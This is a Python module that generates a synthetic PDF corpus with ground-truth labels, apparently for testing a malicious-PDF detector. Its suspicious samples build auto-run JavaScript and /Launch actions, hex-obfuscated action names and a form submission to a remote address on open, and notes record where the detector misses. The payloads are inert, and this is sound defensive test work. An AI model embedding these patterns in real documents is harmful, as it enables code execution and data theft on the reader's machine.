"""Synthetic, harmless PDF corpus with ground truth. Nothing here is real malware or exploit code."""

import zlib
from dataclasses import dataclass
from io import BytesIO

from pypdf import PdfWriter

SCRIPT = b"(// inert fixture)"


@dataclass(frozen=True)
class Document:
    id: str
    label: str  # benign | informational | suspicious
    title: str
    expected_indicators: frozenset
    expected_severity: str
    data: bytes
    gap: str = ""  # why the detector is known to miss part of the ground truth


def raw_pdf(catalog: bytes = b"", page: bytes = b"", objects: tuple = ()) -> bytes:
    """A one-page PDF with a correct cross-reference table, giving full control over its dictionaries."""
    bodies = [
        b"<< /Type /Catalog /Pages 2 0 R " + catalog + b" >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] " + page + b" >>",
        *objects,
    ]
    out = bytearray(b"%PDF-1.7\n")
    offsets = []
    for number, body in enumerate(bodies, start=1):
        offsets.append(len(out))
        out += f"{number} 0 obj\n".encode() + body + b"\nendobj\n"
    xref = len(out)
    out += f"xref\n0 {len(bodies) + 1}\n0000000000 65535 f \n".encode()
    out += b"".join(f"{offset:010d} 00000 n \n".encode() for offset in offsets)
    out += f"trailer\n<< /Size {len(bodies) + 1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n".encode()
    return bytes(out)


def flate_stream(content: bytes) -> bytes:
    compressed = zlib.compress(content, 9)
    header = f"<< /Filter /FlateDecode /Length {len(compressed)} >>\nstream\n".encode()
    return header + compressed + b"\nendstream"


def _written(writer: PdfWriter) -> bytes:
    buffer = BytesIO()
    writer.write(buffer)
    return buffer.getvalue()


def multi_page_pdf() -> bytes:
    writer = PdfWriter()
    for _ in range(3):
        writer.add_blank_page(width=300, height=300)
    writer.add_metadata({"/Title": "Quarterly summary", "/Author": "Fixture Author"})
    return _written(writer)


def attachment_pdf() -> bytes:
    writer = PdfWriter()
    writer.add_blank_page(width=300, height=300)
    writer.add_attachment("notes.txt", b"harmless attachment")
    return _written(writer)


def encrypted_pdf() -> bytes:
    writer = PdfWriter()
    writer.add_blank_page(width=300, height=300)
    writer.encrypt("training-password")
    return _written(writer)


def _document(identifier, label, title, indicators, severity, data, gap=""):
    return Document(identifier, label, title, frozenset(indicators), severity, data, gap)


def build_corpus() -> list[Document]:
    link = b"/Annots [<< /Type /Annot /Subtype /Link /Rect [0 0 9 9] /A << /S /URI /URI (https://example.org/) >> >>]"
    rich = b"/Annots [<< /Type /Annot /Subtype /RichMedia /Rect [0 0 9 9] /RichMediaContent << >> >>]"
    script_action = b"<< /S /JavaScript /JS " + SCRIPT + b" >>"
    js = {"/JavaScript", "/JS"}
    return [
        _document("B01", "benign", "Blank single page", [], "low", raw_pdf()),
        _document("B02", "benign", "Three pages with metadata", [], "low", multi_page_pdf()),
        _document("B03", "benign", "Ordinary web link", [], "low", raw_pdf(page=link)),
        _document(
            "B04",
            "benign",
            "Compressed page content",
            [],
            "low",
            raw_pdf(page=b"/Contents 4 0 R", objects=(flate_stream(b"0 0 m 100 100 l S"),)),
        ),
        _document("I01", "informational", "Harmless attachment", ["/EmbeddedFile"], "low", attachment_pdf()),
        _document(
            "I02",
            "informational",
            "XFA form",
            ["/XFA"],
            "low",
            raw_pdf(catalog=b"/AcroForm << /Fields [] /XFA [] >>"),
        ),
        _document(
            "I03",
            "informational",
            "Page action without script",
            ["/AA"],
            "low",
            raw_pdf(page=b"/AA << /O << /S /GoTo /D [3 0 R /Fit] >> >>"),
        ),
        _document(
            "I04",
            "informational",
            "RichMedia annotation",
            ["/RichMedia"],
            "low",
            raw_pdf(page=rich),
            gap="The detector matches a /RichMedia dictionary key; this annotation names it as a /Subtype value.",
        ),
        _document(
            "S01",
            "suspicious",
            "Script that runs on open",
            js | {"/OpenAction"},
            "high",
            raw_pdf(catalog=b"/OpenAction " + script_action),
        ),
        _document(
            "S02",
            "suspicious",
            "Launch action that runs on open",
            ["/OpenAction", "/Launch"],
            "high",
            raw_pdf(catalog=b"/OpenAction << /S /Launch /F (inert-fixture.txt) >>"),
        ),
        _document(
            "S03",
            "suspicious",
            "Document-level named script",
            js,
            "medium",
            raw_pdf(catalog=b"/Names << /JavaScript << /Names [(init) " + script_action + b"] >> >>"),
        ),
        _document(
            "S04",
            "suspicious",
            "Script that runs when a page opens",
            js | {"/AA"},
            "medium",
            raw_pdf(page=b"/AA << /O " + script_action + b" >>"),
        ),
        _document(
            "S05",
            "suspicious",
            "Script in an unreferenced object",
            js,
            "medium",
            raw_pdf(objects=(script_action,)),
        ),
        _document(
            "S06",
            "suspicious",
            "Hex-obfuscated action names",
            js | {"/OpenAction"},
            "high",
            raw_pdf(catalog=b"/OpenAction << /S /J#61vaScript /J#53 " + SCRIPT + b" >>"),
        ),
        _document(
            "S07",
            "suspicious",
            "Form data sent to a remote address on open",
            ["/OpenAction"],
            "medium",
            raw_pdf(catalog=b"/OpenAction << /S /SubmitForm /F (https://example.org/collect) >>"),
            gap="No rule covers form submission; only the open trigger is scored, which stays below the threshold.",
        ),
    ]
